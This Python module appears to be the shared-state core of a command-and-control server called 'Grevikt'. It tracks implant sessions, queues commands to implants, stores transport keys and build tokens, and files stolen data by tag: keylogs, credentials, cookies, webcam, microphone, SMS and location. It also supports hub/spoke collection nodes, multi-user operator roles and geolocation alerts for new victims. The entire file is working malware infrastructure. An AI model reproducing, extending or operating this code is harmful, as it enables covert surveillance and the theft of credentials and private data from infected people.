import asyncio
import json
import os
import secrets
from pathlib import Path

from fastapi import Request, WebSocket
from .codegen.constants import get_output_dir
from .secrets import get_secret

_ENV_FILE = Path(__file__).parent.parent / ".env"
if _ENV_FILE.exists():
    for _line in _ENV_FILE.read_text().splitlines():
        _line = _line.strip()
        if _line and not _line.startswith("#") and "=" in _line:
            _k, _, _v = _line.partition("=")
            os.environ.setdefault(_k.strip(), _v.strip())

_DEFAULT_EXFIL_DIR   = Path(__file__).parent.parent / "exfil"
_DEFAULT_PAYLOAD_DIR = Path(__file__).parent.parent / "payloads"
_DEFAULT_EXFIL_DIR.mkdir(exist_ok=True)
_DEFAULT_PAYLOAD_DIR.mkdir(exist_ok=True)

# Legacy constants — kept so old `from state import EXFIL_DIR` still compiles.
# Request handlers should call get_exfil_dir() / get_payload_dir() instead.
EXFIL_DIR   = _DEFAULT_EXFIL_DIR
PAYLOAD_DIR = _DEFAULT_PAYLOAD_DIR


def get_exfil_dir() -> Path:
    """Return the live exfil storage path (reads server_config cache, falls back to default)."""
    try:
        from . import server_config as _sc
        d = _sc.get("exfil_dir", "")
        if d:
            p = Path(d)
            p.mkdir(parents=True, exist_ok=True)
            return p
    except Exception:
        pass
    return _DEFAULT_EXFIL_DIR


def get_payload_dir() -> Path:
    """Return the live payload storage path (reads server_config cache, falls back to default)."""
    try:
        from . import server_config as _sc
        d = _sc.get("payload_dir", "")
        if d:
            p = Path(d)
            p.mkdir(parents=True, exist_ok=True)
            return p
    except Exception:
        pass
    return _DEFAULT_PAYLOAD_DIR


OPERATOR_TOKEN  = os.environ.get("GREVIKT_OPERATOR_TOKEN") or secrets.token_urlsafe(24)
OPERATOR_COOKIE = "grevikt_operator"
SERVER_DOMAIN   = os.environ.get("SERVER_DOMAIN", "")
DECOY_URL       = os.environ.get("DECOY_URL", "https://www.google.com")
DEV_DIRECT_CONNECT = os.environ.get("DEV_DIRECT_CONNECT", "0") == "1"

# ── Hub / Spoke config ────────────────────────────────────────────────────────
# Set GREVIKT_ROLE=spoke on collection nodes; leave unset (or hub) on the
# ops-center.  Spokes run listeners only — the UI, builds, and admin routes
# are disabled.
IS_SPOKE       = os.environ.get("GREVIKT_ROLE", "hub").lower() == "spoke"
IS_HUB         = not IS_SPOKE
SPOKE_ID       = os.environ.get("SPOKE_ID", "spoke-default")
SPOKE_HUB_URL  = os.environ.get("SPOKE_HUB_URL", "")   # wss://hub.example.com/ws/spoke
SPOKE_SECRET   = get_secret("SPOKE_SECRET")     # shared secret, same on hub + spoke
# Public URL of THIS spoke — how operators' browsers reach it for file downloads.
# Only required on spoke nodes.  e.g. https://spoke-a.example.com
SPOKE_PUBLIC_URL = os.environ.get("SPOKE_PUBLIC_URL", "")

# Hooks called by broadcast_live() after the normal WS broadcast.
# Used by spoke_client to forward events to the hub.
_broadcast_hooks: list = []


async def get_server_domain() -> str:
    from .server_config import get_config
    cfg = await get_config()
    return cfg.get("server_domain") or SERVER_DOMAIN


async def get_decoy_url() -> str:
    from .server_config import get_config
    cfg = await get_config()
    return cfg.get("decoy_url") or DECOY_URL


shell_sessions: dict = {}

live_ws_clients: set = set()

live_ws_users: dict[WebSocket, dict] = {}

session_watchers: dict[str, set[WebSocket]] = {}
session_shadow_writers: dict[str, set[WebSocket]] = {}

active_listeners: dict[str, dict] = {}

draining: bool = False


def register_listener(name: str, ltype: str, port: int, task: asyncio.Task):
    active_listeners[name] = {
        "name": name,
        "type": ltype,
        "port": port,
        "status": "running",
        "task": task,
    }

def get_online_operators() -> list[dict]:
    seen = {}
    for ws, user in live_ws_users.items():
        uid = user.get("id", "")
        if uid and uid not in seen:
            seen[uid] = {"id": uid, "username": user.get("username", ""), "role": user.get("role", ""), "session_count": 0}
    for sess in shell_sessions.values():
        uid = getattr(sess, "user_id", None)
        if uid and uid in seen:
            seen[uid]["session_count"] += 1
    return list(seen.values())

exfil_events: list[dict] = []

exfil_cmd_writers: dict[str, asyncio.StreamWriter] = {}

# Commands for exfil sessions, held until the implant's socket is live.
# The implant reads <<<CMD:...>>> frames from its exfil connection, so a
# command written to a stale writer is lost. Queue it and send it on the
# next frame the implant reports.
exfil_pending_cmds: dict[str, list[str]] = {}

transport_keys: dict[bytes, bytes] = {}

http_sessions: dict[str, str] = {}
http_sessions_rev: dict[str, str] = {}
http_pending_cmds: dict[str, str] = {}
http_auth_tokens: set[str] = set()
http_shell_inputs: dict[str, list[str]] = {}
http_shell_outputs: dict[str, asyncio.Queue] = {}

build_token_to_user: dict[str, str] = {}

encrypt_keys: dict[str, list[dict]] = {}

seal_session_keys: dict[str, bytes] = {}

http_desktop_viewers: dict[str, set] = {}
http_desktop_inputs: dict[str, list[str]] = {}


loader_pending: dict[str, tuple[bytes, str]] = {}

server_sign_keys: dict[str, str] = {}
tcp_sign_keys: dict[bytes, str] = {}

gate_tokens: set[str] = set()
gate_token_to_id: dict[str, str] = {}   # token → gate_id, populated at startup + gate creation
gate_pending_cmds: dict[str, list[str]] = {}


TAG_SUBDIRS = {
    "SCREENSHOT":    "screenshots",
    "WEBCAM":        "screenshots",
    "CLIPBOARD_IMG": "screenshots",
    "CAMERA":        "screenshots",
    "KEYLOG":        "keylog",
    "CLIPBOARD":     "clipboard",
    "RECON":         "recon",
    "AUDIO":         "audio",
    "MICROPHONE":    "audio",
    "FILE":          "files",
    "CREDS":         "credentials",
    "COOKIES":       "credentials",
    "SMS":           "sms",
    "LOCATION":      "location",
    "DEBUG":         "debug",
    "BOF_OUTPUT":    "bof",
}

CONTENT_TYPES = {
    ".bmp":    "image/bmp",
    ".txt":    "text/plain; charset=utf-8",
    ".wav":    "audio/wav",
    ".bin":    "application/octet-stream",
    ".png":    "image/png",
    ".jpg":    "image/jpeg",
    ".jpeg":   "image/jpeg",
    ".pdf":    "application/pdf",
    ".csv":    "text/csv",
    ".xml":    "text/xml",
    ".json":   "application/json",
    ".docx":   "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
    ".xlsx":   "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
    ".pptx":   "application/vnd.openxmlformats-officedocument.presentationml.presentation",
    ".doc":    "application/msword",
    ".xls":    "application/vnd.ms-excel",
    ".pem":    "text/plain; charset=utf-8",
    ".conf":   "text/plain; charset=utf-8",
    ".config": "text/plain; charset=utf-8",
    ".kdbx":   "application/octet-stream",
    ".pfx":    "application/octet-stream",
    ".p12":    "application/octet-stream",
    ".key":    "application/octet-stream",
}


def _tag_from_filename(name: str) -> str:
    return name.split("_")[0].upper() if "_" in name else "FILE"


def get_user_disk_bytes(user_id: str) -> int:
    import os
    total = 0
    for sid, s in shell_sessions.items():
        if getattr(s, "user_id", None) != user_id:
            continue
        session_dir = get_exfil_dir() / sid
        if session_dir.is_dir():
            for root, _dirs, files in os.walk(session_dir):
                for f in files:
                    try:
                        total += os.path.getsize(os.path.join(root, f))
                    except OSError:
                        pass
    return total


def _load_transport_keys():
    output_dir = get_output_dir()
    if not output_dir.exists():
        return
    for cfg_file in output_dir.glob("*/build_config.json"):
        try:
            cfg = json.loads(cfg_file.read_text())
            key_hex = cfg.get("transport_key_hex")
            fingerprint = None
            if key_hex and len(key_hex) == 64:
                key_bytes = bytes.fromhex(key_hex)
                fingerprint = key_bytes[:4]
                transport_keys[fingerprint] = key_bytes
            token = cfg.get("http_auth_token")
            if token:
                http_auth_tokens.add(str(token))
            sign_pem_file = cfg_file.parent / ".server_sign_privkey.pem"
            if sign_pem_file.exists():
                pem = sign_pem_file.read_text().strip()
                if pem:
                    if token:
                        server_sign_keys[str(token)] = pem
                    if fingerprint:
                        tcp_sign_keys[fingerprint] = pem
        except Exception:
            continue


def register_transport_key(key_hex: str):
    if key_hex and len(key_hex) == 64:
        key_bytes = bytes.fromhex(key_hex)
        transport_keys[key_bytes[:4]] = key_bytes


def register_http_auth_token(token: str, user_id: str = None):
    if token:
        http_auth_tokens.add(str(token))
        if user_id:
            build_token_to_user[str(token)] = user_id


def verify_http_auth(request: Request) -> bool:
    if not http_auth_tokens:
        return False
    supplied = request.headers.get("X-Grevikt-Build", "")
    if not supplied:
        return False
    return any(secrets.compare_digest(supplied, token) for token in http_auth_tokens)


def get_user_id_for_build_token(request: Request) -> str | None:
    supplied = request.headers.get("X-Grevikt-Build", "")
    if not supplied:
        return None
    for token, uid in build_token_to_user.items():
        if secrets.compare_digest(supplied, token):
            return uid
    return None


def get_request_user(request: Request) -> dict | None:
    return getattr(request.state, "user", None)


def get_request_user_id(request: Request) -> str | None:
    user = get_request_user(request)
    return user["id"] if user else None


ROLE_LEVELS = {
    "user": 0,
    "support": 1,
    "operator": 2,
    "admin": 3,
    "owner": 4,
}

ALL_ADMIN_ROLES = {"support", "operator", "admin", "owner"}


def get_role_level(role: str) -> int:
    return ROLE_LEVELS.get(role, 0)


def has_role_level(request: Request, min_role: str) -> bool:
    user = get_request_user(request)
    if user is None:
        return False
    return get_role_level(user.get("role", "user")) >= get_role_level(min_role)


def is_admin(request: Request) -> bool:
    user = get_request_user(request)
    if user is None:
        return False
    return user.get("role") in ALL_ADMIN_ROLES


def revoke_http_auth_token(token: str):
    http_auth_tokens.discard(str(token))


def verify_gate_token(request: Request) -> bool:
    if DEV_DIRECT_CONNECT:
        return True
    supplied = request.headers.get("X-Gate-Token", "")
    if not supplied:
        return False
    return any(secrets.compare_digest(supplied, t) for t in gate_tokens)


def verify_gate_token_raw(supplied: str) -> str | None:
    """Return gate_id if valid, empty string for DEV_DIRECT_CONNECT, None if rejected."""
    if DEV_DIRECT_CONNECT:
        return ""
    if not supplied:
        return None
    for token in gate_tokens:
        if secrets.compare_digest(supplied, token):
            return gate_token_to_id.get(token, "")
    return None


_PERSIST_EVENT_TYPES = {"exfil", "session_new", "session_closed"}

# Event types that are scoped to a single session's owner.
# Non-admin users only receive these if they own the session.
_USER_SCOPED_EVENT_TYPES = {"session_new", "session_closed", "exfil",
                             "shell_output", "shell_ready", "session_update",
                             "notif_new"}

# Cache session_id → user_id so session_closed can still be filtered after
# the session has been removed from shell_sessions.
_session_owner_cache: dict[str, str] = {}


def _event_owner_uid(event: dict) -> str | None:
    """Return the user_id that owns the session this event belongs to, or None."""
    etype = event.get("type", "")
    if etype == "notif_new":
        return event.get("user_id")
    sid = None
    if etype in ("session_new", "session_closed", "shell_output", "shell_ready", "session_update"):
        sid = event.get("id") or event.get("session_id")
    elif etype == "exfil":
        sid = event.get("session") or event.get("session_id")
    if not sid:
        return None
    # Prefer live session lookup; fall back to cache (needed for session_closed).
    session = shell_sessions.get(sid)
    uid = getattr(session, "user_id", None) if session else None
    if uid:
        _session_owner_cache[sid] = uid
        return uid
    return _session_owner_cache.get(sid)


async def _persist_live_event(event: dict):
    try:
        from . import database as _db
        await _db.insert_live_event(event)
    except Exception:
        pass


async def _fire_user_notification(etype: str, event: dict, user_id: str):
    import time as _time
    try:
        from . import database as _db
        cat, title, body, link = "", "", "", "#/dashboard"
        if etype == "session_new":
            sid = event.get("id", "")
            session = shell_sessions.get(sid)
            hostname = getattr(session, "hostname", "") or sid[:16] if session else sid[:16]
            os_name = getattr(session, "os", "") or event.get("os", "unknown")
            cat, title, body = "session", f"New session: {hostname}", f"{os_name} from {event.get('addr', '')}"
        elif etype == "exfil":
            tag = event.get("tag", "DATA")
            sid = event.get("session") or event.get("session_id", "")
            cat, title, body = "exfil", f"Exfil received: {tag}", f"Session {sid[:16]}" if sid else ""
        else:
            return
        nid = await _db.create_user_notification(user_id, cat, title, body, link)
        notif = {"id": nid, "user_id": user_id, "category": cat, "title": title,
                 "body": body, "link": link, "read": 0, "created_at": int(_time.time())}
        asyncio.ensure_future(broadcast_live({"type": "notif_new", "user_id": user_id, "notif": notif}))
    except Exception:
        pass


async def _broadcast_admin_notif(title: str, body: str, link: str, nid: str):
    """Push admin_notif_new to all connected admin/operator WS clients."""
    import time as _time
    event = {"type": "admin_notif_new", "id": nid, "title": title,
             "body": body, "link": link, "created_at": int(_time.time())}
    dead = set()
    for ws, user in list(live_ws_users.items()):
        if user.get("role", "user") not in ALL_ADMIN_ROLES:
            continue
        if ws not in live_ws_clients:
            continue
        try:
            await ws.send_json(event)
        except Exception:
            dead.add(ws)
    live_ws_clients.difference_update(dead)


async def broadcast_live(event: dict):
    etype = event.get("type", "")
    owner_uid = _event_owner_uid(event) if etype in _USER_SCOPED_EVENT_TYPES else None
    # Clean up cache entry after session_closed is processed.
    if etype == "session_closed":
        _session_owner_cache.pop(event.get("id", ""), None)

    dead = set()
    for ws in list(live_ws_clients):
        # Gate per-user events: only the owner or privileged roles see them.
        if owner_uid and etype in _USER_SCOPED_EVENT_TYPES:
            ws_user = live_ws_users.get(ws, {})
            if (ws_user.get("id") != owner_uid
                    and ws_user.get("role", "user") not in ALL_ADMIN_ROLES):
                continue
        try:
            await ws.send_json(event)
        except Exception:
            dead.add(ws)
    live_ws_clients.difference_update(dead)

    if etype in _PERSIST_EVENT_TYPES:
        asyncio.ensure_future(_persist_live_event(event))

    if etype == "session_new":
        asyncio.ensure_future(_webhook_session_new(event))

    if owner_uid and etype in ("session_new", "exfil"):
        asyncio.ensure_future(_fire_user_notification(etype, event, owner_uid))

    for hook in _broadcast_hooks:
        asyncio.ensure_future(hook(event))


async def _webhook_session_new(event: dict):
    try:
        from .webhooks import notify_session_connect, notify_new_country_session
        sid = event.get("id", "")
        addr = event.get("addr", "")
        session = shell_sessions.get(sid)
        hostname = getattr(session, "hostname", "") or sid[:16] if session else sid[:16]
        os_name = getattr(session, "os", "") or event.get("os", "unknown")
        user_id = getattr(session, "user_id", "") if session else ""
        from . import database as _db
        owner = await _db.get_user_by_id(user_id) if user_id else None
        username = owner["username"] if owner else "unknown"

        await notify_session_connect(sid, hostname, os_name, username)

        nid = await _db.create_admin_notification(
            "session", f"New session: {hostname}",
            f"{os_name} from {addr} (owner: {username})", f"#/dashboard")
        asyncio.ensure_future(_broadcast_admin_notif(
            f"New session: {hostname}",
            f"{os_name} from {addr} (owner: {username})", "#/dashboard", nid))

        geo = await _db.geolookup(addr)
        if geo and geo.get("country"):
            country = geo["country"]
            from . import database as db2
            existing = await db2.get_db()
            rows = await existing.execute_fetchall(
                "SELECT DISTINCT country FROM sessions WHERE user_id = ? AND country IS NOT NULL",
                (user_id,)) if user_id else []
            known = {r["country"] for r in rows}
            if country not in known:
                await notify_new_country_session(sid, hostname, country, username)
    except Exception:
        pass


async def close_session(session_id: str):
    from .sessions import ShellSession, ExfilSession
    session = shell_sessions.pop(session_id, None)
    if session is None:
        return

    if isinstance(session, ShellSession):
        session.done.set()
    elif isinstance(session, ExfilSession) and session.shell_done:
        session.shell_done.set()

    http_sid = http_sessions_rev.pop(session_id, None)
    if http_sid:
        http_sessions.pop(http_sid, None)
        http_pending_cmds.pop(http_sid, None)
        http_shell_inputs.pop(http_sid, None)
        http_shell_outputs.pop(http_sid, None)
        seal_session_keys.pop(http_sid, None)
        from . import database as _db
        await _db.delete_live_session(http_sid)

    try:
        from . import database as _db2
        await _db2.mark_session_disconnected(session_id)
    except Exception:
        pass
    await broadcast_live({"type": "session_closed", "id": session_id})
